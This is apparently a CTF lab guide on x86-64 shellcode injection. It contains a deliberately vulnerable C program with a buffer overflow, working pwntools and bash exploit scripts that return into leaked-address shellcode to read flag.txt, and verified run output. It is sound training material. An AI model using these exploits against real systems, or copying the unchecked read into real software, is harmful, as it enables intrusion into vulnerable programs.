# Shellcode injection

> **Category:** PWN · Stack · **Difficulty:** Beginner → Intermediate · **Owner:** P3 · **Lab demo:** `solves/s03_shellcode.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [ret2win (stack overflow to a win function)](../ret2win/README.md) · [ROP chains (ret2syscall)](../rop-chains/README.md)
> **Practice first:** exercise P03 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** The stack is executable (NX off): place machine code in the buffer and return to it.
- **Objective:** Run your own code (read the flag or spawn a shell).
- **Concepts:** NX, shellcode, buffer address (leak or fixed), NOP sled.
- **Typical difficulty:** Beginner (address leaked) to Intermediate (find the address, bad characters, size limits).

## Recognition

- `checksec`: NX disabled / `RWX` segments.
- The program prints a stack address (`Buffer is at 0x7ffd…`).
- Challenge mentions *shellcode*, *execute*, *assembly*.

## Prerequisites

- x86-64 Linux syscalls (`execve` = 59, `open/read/write`).
- Shellcode must avoid bytes the input function stops at (0x0a for gets/fgets, 0x00 for strcpy).
- Stack frame (x86-64, frame pointer): `[buffer ... ][saved rbp 8B][return address 8B]`. Offset to the return address = buffer distance below rbp + 8.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| checksec | Which protections are on | `checksec --file=./chall` |
| pwntools | Talk to the process/server, pack addresses, find gadgets | `from pwn import *; p64(addr); process('./chall')` |
| pwntools `shellcraft` | Ready shellcode | `asm(shellcraft.sh())`, `asm(shellcraft.cat('flag.txt'))` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- `challenges/pwn/scripts/find_offset.py ./chall` (static) or `--cyclic` (crash + core file)
- `challenges/pwn/scripts/exploit_template.py ./chall > exploit.py` (local / GDB / REMOTE skeleton)

## Solving workflow

1. Confirm NX is off.
2. Get the buffer address (leak, or fixed address when ASLR is off/non-PIE global buffer).
3. Offset to the return address.
4. Payload = shellcode, padded to the offset, then the buffer address.
5. If it crashes: check bad bytes, add a NOP sled, verify the address in gdb.

**If that fails:**
- No leak: jump through a `jmp rsp`/`call rax` gadget.
- Tiny buffer: stage-1 shellcode that `read`s a bigger stage 2.
- Seccomp blocks execve: open/read/write shellcode (ORW).

## Worked example (verified in the local lab)

Executable stack; the program leaks the address of a 128-byte buffer and reads 256 bytes into it.

Challenge files (`public/03/`): `03_shellcode.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/03_shellcode.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/03_shellcode.c`_

```c
#include "common.h"
/* Executable stack + leaked buffer address: jump to your own shellcode. */
void vuln(void) {
    char buf[128];
    printf("Buffer is at %p\n", (void *)buf);
    printf("Send your payload: ");
    read(0, buf, 256);                 /* 256 > 128 */
}

int main(void) { setup(); vuln(); puts("Bye."); return 0; }
```
<!-- END lab-source src/03_shellcode.c -->

<!-- BEGIN demo-code s03 -->
_File: `challenges/pwn/scripts/lab/solves/s03_shellcode.py`_

```python
"""03 Shellcode: executable stack + leaked buffer address -> put shellcode in buf and return to it."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import asm, shellcraft, p64

elf, path, _ = chall("03")
show("protections", protections(elf))
off = buffer_offset(path)
show("offset to return address", off)
_, io = start("03")
io.recvuntil(b"Buffer is at ")
buf = int(io.recvline().strip(), 16)
show("leaked buffer address", hex(buf))
step("Shellcode: open/read/write flag.txt to stdout (no shell needed), then exit")
sc = asm(shellcraft.cat("flag.txt") + shellcraft.exit(0))
show("shellcode length", len(sc))
payload = sc.ljust(off, b"\x90") + p64(buf)
io.sendafter(b"payload: ", payload)
out = io.recvall(timeout=3)
show("program output", out)
done(find_flag(out))
```
<!-- END demo-code s03 -->

Output of the verified run:

<!-- BEGIN demo-output s03 -->
```text
$ python3 solves/s03_shellcode.py
protections: arch=amd64 RELRO=Partial canary=False NX=None PIE=False
    disassembly: 401218:	lea    rax,[rbp-0x80]  ->  buffer at rbp-0x80
    offset to return address: 136
    leaked buffer address: 0x7ffd79898cf0
[*] Shellcode: open/read/write flag.txt to stdout (no shell needed), then exit
    shellcode length: 51
    program output: b'FLAG{your_code_on_their_stack}\n'
[+] FLAG: FLAG{your_code_on_their_stack}
```
<!-- END demo-output s03 -->

**Why it works:** the return address is overwritten with the leaked buffer address, so `vuln` returns into the shellcode, which prints flag.txt.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s03 -->
_File: `challenges/pwn/scripts/lab/solves/s03_shellcode.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 03 Shellcode from a Kali terminal: run the binary as a bash coprocess, read the leaked buffer address,
# build shellcode with pwntools' `shellcraft` CLI and send it.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/03
checksec --file=./chall 2>&1 | grep -E 'RELRO|Stack|Canary|NX|PIE'
shellcraft -f raw amd64.linux.cat flag.txt > /tmp/sc03          # pwntools CLI: open/read/write flag.txt
shellcraft -f raw amd64.linux.exit 0 >> /tmp/sc03
echo "[*] shellcode: $(stat -c %s /tmp/sc03) bytes"
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"        # keep the pipes even after the process exits
read -t 5 -r line <&$IN; echo "    $line"
addr=${line##* }
python3 -c "import sys,struct; sc=open('/tmp/sc03','rb').read(); sys.stdout.buffer.write(sc.ljust(136, b'\x90') + struct.pack('<Q', $addr))" >&$OUT
timeout 3 cat <&$IN | tee /tmp/o03 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o03 | head -1)"
```
<!-- END demo-kali s03 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s03 -->
```text
$ bash solves/s03_shellcode.sh
RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled on new kernels
    PIE:        No PIE (0x400000)
    Stack:      Executable
[*] shellcode: 51 bytes
    Buffer is at 0x7ffdbbb05580
Send your payload: FLAG{your_code_on_their_stack}
[+] FLAG: FLAG{your_code_on_their_stack}
```
<!-- END demo-kali-output s03 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Using a shell (`shellcraft.sh()`) and forgetting to send a command afterwards.
- Shellcode containing a newline byte with gets/fgets.
- Address from gdb differs from the real run (environment variables shift the stack).

### Advanced techniques and variations

- Alphanumeric / restricted-charset shellcode; egg hunters.
- Return to shellcode on the heap or in a global buffer when the stack address is unknown.

## Quick reference

| Clue / situation | First action |
|---|---|
| NX off + leak | shellcode + leaked address |
| seccomp | ORW shellcode |
